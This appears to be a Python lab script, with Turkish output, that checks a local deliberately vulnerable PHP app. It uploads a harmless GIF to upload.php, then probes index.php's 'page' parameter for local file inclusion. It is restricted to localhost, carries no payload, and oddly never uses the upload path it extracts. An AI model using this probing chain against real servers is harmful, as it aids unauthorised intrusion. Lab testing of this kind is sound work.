#!/usr/bin/env python3

import re
import secrets
import requests
from urllib.parse import urlparse

BASE_URL = "http://127.0.0.1/zehirli"

GIF_DATA = bytes.fromhex(
    "47494638396101000100800000000000"
    "ffffff2c00000000010001000002024401003b"
)

def validate_target(url):
    parsed = urlparse(url)

    allowed_hosts = {"127.0.0.1", "localhost", "::1"}

    if parsed.scheme != "http" or parsed.hostname not in allowed_hosts:
        raise ValueError(
            "Yalnızca yerel Kali laboratuvarı kullanılabilir."
        )


def main():

    validate_target(BASE_URL)

    session = requests.Session()
    session.trust_env = False

    filename = f"test-{secrets.token_hex(4)}.gif"

    print("[1] Yerel laboratuvar kontrol edildi.")

    print("[2] GIF hazırlanıyor...")

    upload = session.post(
        BASE_URL + "/upload.php",
        files={
            "avatar": (
                filename,
                GIF_DATA,
                "image/gif"
            )
        },
        timeout=10
    )

    print("[+] Upload HTTP:", upload.status_code)

    if not upload.ok:
        print("[-] Yükleme başarısız.")
        return

    body = upload.content.decode("utf-8", errors="replace")

    match = re.search(
        r"(uploads/[A-Za-z0-9._/-]+\.gif)",
        body
    )

    if not match:
        print("[-] Sunucu yanıtından dosya yolu bulunamadı.")
        print(body[:500])
        return

    file_path = match.group(1)

    print("[+] Dosya yolu:", file_path)

    print("[3] LFI kontrolü yapılıyor...")

    result = session.get(
        BASE_URL + "/index.php",
        params={"page": "uploads/lfi-proof.txt"},
        timeout=10
    )

    print("[+] LFI HTTP:", result.status_code)

    if "LFI_TEST_BASARILI" in result.text:
        print("[+] LFI doğrulandı.")

    else:
        print("[-] LFI testi başarısız.")
        print("Dosya yolunu ve PHP yanıtını kontrol et.")


if __name__ == "__main__":
    try:
        main()
    except requests.RequestException as error:
        print("HTTP hatası:", error)
    except ValueError as error:
        print("Hedef hatası:", error)
